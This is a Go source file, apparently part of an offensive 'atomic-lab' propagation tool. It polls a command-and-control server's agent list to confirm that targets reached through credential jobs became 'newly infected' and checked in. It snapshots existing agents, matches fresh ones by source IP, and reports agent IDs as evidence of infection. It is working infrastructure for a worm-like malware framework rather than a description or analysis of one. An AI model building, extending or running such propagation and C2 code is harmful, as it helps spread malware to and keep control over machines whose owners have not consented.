package main

import (
	"context"
	"crypto/tls"
	"crypto/x509"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"strings"
	"sync"
	"time"

	"atomic-lab/internal/propagation"
	"atomic-lab/internal/propagatorrpc"
)

const onlineVerificationMethod = "c2_agent_poll_new_ip"

// c2AgentRecord is the subset of GET /api/v1/agents the worker uses to
// confirm that a newly infected target actually checked in. It intentionally
// carries no credentials or task data.
type c2AgentRecord struct {
	AgentID   string `json:"agent_id"`
	EnrollID  string `json:"enroll_id,omitempty"`
	SourceIP  string `json:"source_ip"`
	State     string `json:"state"`
	FirstSeen int64  `json:"first_seen"`
	LastSeen  int64  `json:"last_seen"`
	Online    bool   `json:"online"`
}

type c2AgentsResponse struct {
	Agents []c2AgentRecord `json:"agents"`
}

// agentLister is the narrow read-only C2 API surface needed for online
// verification. Tests provide a deterministic in-memory implementation.
type agentLister interface {
	ListAgents(ctx context.Context) ([]c2AgentRecord, error)
}

// c2AgentLister polls the C2's read-only agents endpoint with a bearer token.
// The token is never logged or included in errors.
type c2AgentLister struct {
	baseURL     string
	bearerToken string
	httpClient  *http.Client
}

func newC2AgentLister(baseURL, caFile, bearerToken string) (*c2AgentLister, error) {
	if strings.TrimSpace(baseURL) == "" {
		return nil, fmt.Errorf("online verify: API base URL required")
	}
	if _, err := url.ParseRequestURI(baseURL); err != nil {
		return nil, fmt.Errorf("online verify: invalid API base URL: %w", err)
	}
	if strings.TrimSpace(bearerToken) == "" {
		return nil, fmt.Errorf("online verify: API bearer token required (set -api-token or ATOMIC_API_TOKEN)")
	}
	caBytes, err := os.ReadFile(caFile)
	if err != nil {
		return nil, fmt.Errorf("online verify: read API CA: %w", err)
	}
	pool := x509.NewCertPool()
	if !pool.AppendCertsFromPEM(caBytes) {
		return nil, fmt.Errorf("online verify: invalid API CA PEM")
	}
	httpClient := &http.Client{
		Transport: &http.Transport{TLSClientConfig: &tls.Config{RootCAs: pool, MinVersion: tls.VersionTLS13}},
		Timeout:   10 * time.Second,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
	return &c2AgentLister{baseURL: strings.TrimRight(baseURL, "/"), bearerToken: bearerToken, httpClient: httpClient}, nil
}

// ListAgents implements agentLister without mutating C2 state.
func (l *c2AgentLister) ListAgents(ctx context.Context) ([]c2AgentRecord, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, l.baseURL+"/api/v1/agents", nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("Authorization", "Bearer "+l.bearerToken)
	req.Header.Set("Accept", "application/json")
	resp, err := l.httpClient.Do(req)
	if err != nil {
		return nil, fmt.Errorf("online verify: list agents: %w", err)
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(io.LimitReader(resp.Body, (4<<20)+1))
	if err != nil {
		return nil, fmt.Errorf("online verify: read agents response: %w", err)
	}
	if len(body) > 4<<20 {
		return nil, fmt.Errorf("online verify: agents response exceeds 4 MiB")
	}
	if resp.StatusCode != http.StatusOK {
		return nil, fmt.Errorf("online verify: list agents status=%d body=%s", resp.StatusCode, strings.TrimSpace(string(body)))
	}
	var out c2AgentsResponse
	if err := json.Unmarshal(body, &out); err != nil {
		return nil, fmt.Errorf("online verify: decode agents response: %w", err)
	}
	return out.Agents, nil
}

// onlineVerifierFactory captures the API client and timing configuration. A
// fresh verifier (and baseline snapshot) is created for every credential job
// so that pre-existing agents can never be counted as a new infection.
type onlineVerifierFactory struct {
	lister   agentLister
	interval time.Duration
	timeout  time.Duration
}

func newOnlineVerifierFactory(lister agentLister, interval, timeout time.Duration) *onlineVerifierFactory {
	if interval <= 0 {
		interval = 500 * time.Millisecond
	}
	if timeout <= 0 {
		timeout = 10 * time.Second
	}
	return &onlineVerifierFactory{lister: lister, interval: interval, timeout: timeout}
}

type onlineAgentMatch struct {
	AgentID    string
	VerifiedAt int64
}

type onlineVerifier struct {
	lister   agentLister
	interval time.Duration
	timeout  time.Duration
	baseline map[string]struct{}

	mu      sync.Mutex
	claimed map[string]string           // agent_id -> target key
	matches map[string]onlineAgentMatch // target key -> matched fresh agent
}

func (f *onlineVerifierFactory) newVerifier(ctx context.Context) (*onlineVerifier, error) {
	agents, err := f.lister.ListAgents(ctx)
	if err != nil {
		return nil, err
	}
	baseline := make(map[string]struct{}, len(agents))
	for _, a := range agents {
		if a.AgentID != "" {
			baseline[a.AgentID] = struct{}{}
		}
	}
	return &onlineVerifier{
		lister: f.lister, interval: f.interval, timeout: f.timeout, baseline: baseline,
		claimed: make(map[string]string), matches: make(map[string]onlineAgentMatch),
	}, nil
}

func onlineTargetKey(t propagation.Target) string {
	proto := strings.ToLower(strings.TrimSpace(t.Protocol))
	if proto == "" {
		proto = propagation.InferProtocol(t)
	}
	port := t.Port
	if port == 0 {
		port = propagation.DefaultPort(proto)
	}
	return fmt.Sprintf("%s:%d/%s", strings.ToLower(strings.TrimSpace(t.Address)), port, proto)
}

// claim returns a fresh, online agent from the target address that was not in
// the job baseline and has not already been claimed by another target. This is
// deliberately conservative: shared/NAT source addresses cannot be attributed
// to a particular host, and one agent is never counted for two targets.
func (v *onlineVerifier) claim(t propagation.Target, agents []c2AgentRecord) (onlineAgentMatch, bool) {
	key := onlineTargetKey(t)
	v.mu.Lock()
	defer v.mu.Unlock()
	if m, ok := v.matches[key]; ok {
		return m, true
	}
	for _, a := range agents {
		if !a.Online || a.AgentID == "" || strings.TrimSpace(a.SourceIP) != strings.TrimSpace(t.Address) {
			continue
		}
		if _, existed := v.baseline[a.AgentID]; existed {
			continue
		}
		if _, used := v.claimed[a.AgentID]; used {
			continue
		}
		m := onlineAgentMatch{AgentID: a.AgentID, VerifiedAt: time.Now().Unix()}
		v.claimed[a.AgentID] = key
		v.matches[key] = m
		return m, true
	}
	return onlineAgentMatch{}, false
}

// Check implements propagation.JobSpec.OnlineCheck. It polls the C2 agent
// directory until a fresh online agent from the target address appears or the
// verifier timeout / target context expires. It returns true only after the
// match has been recorded so the worker can report the agent_id.
func (v *onlineVerifier) Check(ctx context.Context, t propagation.Target) bool {
	timeout := v.timeout
	if timeout <= 0 {
		timeout = 10 * time.Second
	}
	interval := v.interval
	if interval <= 0 {
		interval = 500 * time.Millisecond
	}
	deadline := time.Now().Add(timeout)
	for {
		agents, err := v.lister.ListAgents(ctx)
		if err == nil {
			if _, ok := v.claim(t, agents); ok {
				return true
			}
		}
		remaining := time.Until(deadline)
		if remaining <= 0 {
			return false
		}
		wait := interval
		if wait > remaining {
			wait = remaining
		}
		timer := time.NewTimer(wait)
		select {
		case <-ctx.Done():
			timer.Stop()
			return false
		case <-timer.C:
		}
	}
}

func (v *onlineVerifier) MatchFor(t propagation.Target) (onlineAgentMatch, bool) {
	if v == nil {
		return onlineAgentMatch{}, false
	}
	v.mu.Lock()
	defer v.mu.Unlock()
	m, ok := v.matches[onlineTargetKey(t)]
	return m, ok
}

// toRPCTargetResult converts a propagation result and, only for status
// "online", attaches the fresh agent evidence recorded by the verifier.
func toRPCTargetResult(r propagation.TargetResult, verifier *onlineVerifier) propagatorrpc.TargetResult {
	rr := propagatorrpc.TargetResult{
		Address: r.Target.Address, Port: r.Target.Port, Protocol: r.Protocol, Status: r.Status,
		CredentialID: r.CredentialID, RemotePath: r.RemotePath, Error: r.Error, ElapsedMs: r.ElapsedMs,
	}
	if r.Status == "online" && verifier != nil {
		if m, ok := verifier.MatchFor(r.Target); ok {
			rr.AgentID = m.AgentID
			rr.VerifiedAt = m.VerifiedAt
			rr.Verification = onlineVerificationMethod
		}
	}
	return rr
}
